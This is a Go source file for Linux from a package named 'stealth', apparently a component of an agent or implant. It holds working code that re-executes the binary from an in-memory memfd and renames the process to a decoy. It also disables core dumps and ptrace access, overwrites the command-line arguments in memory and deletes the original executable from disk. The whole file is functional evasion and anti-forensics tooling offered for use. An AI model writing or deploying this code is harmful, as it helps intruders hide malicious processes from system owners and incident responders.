//go:build linux

package stealth

import (
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"unsafe"

	"golang.org/x/sys/unix"
)

// origArgv holds string headers pointing at the kernel-provided argv memory.
// It is captured during package initialization so the bytes can be overwritten
// after flag parsing and configuration cloning have completed.
var origArgv = append([]string(nil), os.Args...)

// RunningFromMemfd reports whether /proc/self/exe resolves to a memfd image.
func RunningFromMemfd() bool {
	target, err := os.Readlink("/proc/self/exe")
	if err != nil {
		return false
	}
	return strings.HasPrefix(target, "/memfd:") || strings.Contains(target, "/memfd:")
}

// ReexecIfNeeded re-executes the current executable from a memfd on the first
// call. On the memfd stage it verifies the invariant and returns nil.
// Arguments and the entire environment are preserved; STAGE=1 prevents loops.
func ReexecIfNeeded(opts ReexecOptions) error {
	switch stage := os.Getenv(StageEnv); stage {
	case "":
		// First stage: continue below.
	case StageValue:
		if !RunningFromMemfd() {
			return ErrStageMismatch
		}
		return nil
	default:
		return fmt.Errorf("stealth: unexpected %s value", StageEnv)
	}

	exePath, err := os.Executable()
	if err != nil {
		return fmt.Errorf("stealth: locate current executable: %w", err)
	}
	exePath, err = filepath.Abs(exePath)
	if err != nil {
		return fmt.Errorf("stealth: resolve current executable: %w", err)
	}
	src, err := os.Open(exePath)
	if err != nil {
		return fmt.Errorf("stealth: open current executable: %w", err)
	}
	defer src.Close()
	fi, err := src.Stat()
	if err != nil {
		return fmt.Errorf("stealth: stat current executable: %w", err)
	}
	if !fi.Mode().IsRegular() {
		return errors.New("stealth: current executable is not a regular file")
	}

	name := SanitizeMemfdName(opts.MemfdName)
	fd, err := unix.MemfdCreate(name, unix.MFD_ALLOW_SEALING)
	if err != nil {
		// No fallback to a disk file: the caller can continue unmodified.
		return fmt.Errorf("stealth: memfd_create: %w", err)
	}
	defer unix.Close(fd)

	if err := copyToFD(fd, src); err != nil {
		return fmt.Errorf("stealth: write memfd: %w", err)
	}
	if err := unix.Fchmod(fd, 0o700); err != nil {
		return fmt.Errorf("stealth: chmod memfd: %w", err)
	}
	// Sealing is best-effort hardening; exec is still valid on kernels that
	// reject F_ADD_SEALS even though MFD_ALLOW_SEALING was accepted.
	seals := unix.F_SEAL_SEAL | unix.F_SEAL_SHRINK | unix.F_SEAL_GROW | unix.F_SEAL_WRITE
	_, _ = unix.FcntlInt(uintptr(fd), unix.F_ADD_SEALS, seals)

	// The memfd must survive exec so the new process can inspect/use it as
	// its own image. MFD_ALLOW_SEALING alone already omits CLOEXEC; clear the
	// descriptor flag explicitly and fail closed if this cannot be confirmed.
	fdFlags, err := unix.FcntlInt(uintptr(fd), unix.F_GETFD, 0)
	if err != nil {
		return fmt.Errorf("stealth: read fd flags: %w", err)
	}
	if _, err := unix.FcntlInt(uintptr(fd), unix.F_SETFD, fdFlags&^unix.FD_CLOEXEC); err != nil {
		return fmt.Errorf("stealth: clear CLOEXEC: %w", err)
	}

	env := BuildReexecEnv(os.Environ(), exePath)
	argv := append([]string(nil), os.Args...)
	if err := unix.Exec(fmt.Sprintf("/proc/self/fd/%d", fd), argv, env); err != nil {
		// Exec failed: the deferred close releases the memfd and the original
		// disk file has not been touched.
		return fmt.Errorf("stealth: exec memfd: %w", err)
	}
	return nil
}

func copyToFD(fd int, src *os.File) error {
	buf := make([]byte, 128*1024)
	for {
		n, readErr := src.Read(buf)
		if n > 0 {
			data := buf[:n]
			for len(data) > 0 {
				written, writeErr := unix.Write(fd, data)
				if writeErr != nil {
					if writeErr == unix.EINTR {
						continue
					}
					return writeErr
				}
				if written <= 0 {
					return io.ErrShortWrite
				}
				data = data[written:]
			}
		}
		if readErr == io.EOF {
			return nil
		}
		if readErr != nil {
			return readErr
		}
	}
}

// SetProcessName sets the calling thread's comm (visible as /proc/<pid>/comm).
// Other goroutine OS threads may keep their prior comm.
func SetProcessName(name string) error {
	clean := SanitizeProcessName(name)
	buf := make([]byte, 16)
	copy(buf, clean)
	_, _, errno := unix.RawSyscall6(unix.SYS_PRCTL, unix.PR_SET_NAME, uintptr(unsafe.Pointer(&buf[0])), 0, 0, 0, 0)
	if errno != 0 {
		return errno
	}
	return nil
}

// DisableDumping sets PR_SET_DUMPABLE=0: core dumps are suppressed and
// same-UID processes cannot normally ptrace or inspect this process's memory.
// Root/CAP_SYS_PTRACE and kernel-level observers are not prevented.
func DisableDumping() error {
	_, _, errno := unix.RawSyscall6(unix.SYS_PRCTL, unix.PR_SET_DUMPABLE, 0, 0, 0, 0, 0)
	if errno != 0 {
		return errno
	}
	return nil
}

// ScrubArgv overwrites the original argv byte ranges in place with a repeating
// decoy name and reduces os.Args to that single decoy. Callers must clone any
// flag values they still need before calling this.
func ScrubArgv(decoy string) error {
	clean := SanitizeProcessName(decoy)
	for _, orig := range origArgv {
		if len(orig) == 0 {
			continue
		}
		p := unsafe.StringData(orig)
		if p == nil {
			continue
		}
		mem := unsafe.Slice(p, len(orig))
		for i := range mem {
			mem[i] = clean[i%len(clean)]
		}
	}
	os.Args = []string{clean}
	return nil
}

// ApplyRuntime is called in the memfd stage after the agent configuration has
// been parsed and cloned. It verifies the memfd invariant first; on any
// mismatch it returns without destructive action.
func ApplyRuntime(opts RuntimeOptions) error {
	if os.Getenv(StageEnv) != StageValue || !RunningFromMemfd() {
		return ErrStageMismatch
	}

	// Validate the optional deletion target before changing process state.
	var target string
	var unlinkErrs []error
	if opts.UnlinkOriginal {
		var err error
		target, err = originalDeletionTarget(os.Getenv(OriginalEnv))
		if err != nil {
			unlinkErrs = append(unlinkErrs, err)
		}
	}

	var errs []error
	name := opts.ProcessName
	if strings.TrimSpace(name) == "" {
		name = DefaultProcessName
	}
	if err := SetProcessName(name); err != nil {
		errs = append(errs, fmt.Errorf("stealth: set process name: %w", err))
	}
	if err := DisableDumping(); err != nil {
		errs = append(errs, fmt.Errorf("stealth: disable dumping: %w", err))
	}
	if err := ScrubArgv(name); err != nil {
		errs = append(errs, fmt.Errorf("stealth: scrub argv: %w", err))
	}
	// Unlink last, only after the new process has confirmed it is the memfd
	// image and the original path has passed regular-file/ownership checks.
	if opts.UnlinkOriginal && target != "" {
		if err := os.Remove(target); err != nil && !os.IsNotExist(err) {
			errs = append(errs, fmt.Errorf("stealth: unlink original image: %w", err))
		}
	}
	errs = append(errs, unlinkErrs...)
	return errors.Join(errs...)
}

func originalDeletionTarget(raw string) (string, error) {
	if raw == "" {
		return "", errors.New("stealth: original image path is not recorded")
	}
	target := filepath.Clean(raw)
	if !filepath.IsAbs(target) {
		return "", errors.New("stealth: original image path is not absolute")
	}
	if strings.HasPrefix(target, "/proc/") || strings.HasPrefix(target, "/sys/") ||
		strings.HasPrefix(target, "/dev/") || strings.HasPrefix(target, "/memfd:") ||
		strings.Contains(target, " (deleted)") {
		return "", errors.New("stealth: refusing to unlink a non-disk image path")
	}
	fi, err := os.Lstat(target)
	if err != nil {
		return "", fmt.Errorf("stealth: inspect original image: %w", err)
	}
	if fi.Mode()&os.ModeSymlink != 0 || !fi.Mode().IsRegular() {
		return "", errors.New("stealth: refusing to unlink non-regular original image")
	}
	if fi.Mode().Perm()&0o111 == 0 {
		return "", errors.New("stealth: refusing to unlink non-executable original image")
	}
	st, ok := fi.Sys().(*syscall.Stat_t)
	if !ok || st.Uid != uint32(os.Geteuid()) {
		return "", errors.New("stealth: refusing to unlink an image not owned by this user")
	}
	selfFi, err := os.Stat("/proc/self/exe")
	if err != nil {
		return "", fmt.Errorf("stealth: stat memfd image: %w", err)
	}
	if os.SameFile(fi, selfFi) {
		return "", errors.New("stealth: refusing to unlink the currently executing image")
	}
	return target, nil
}
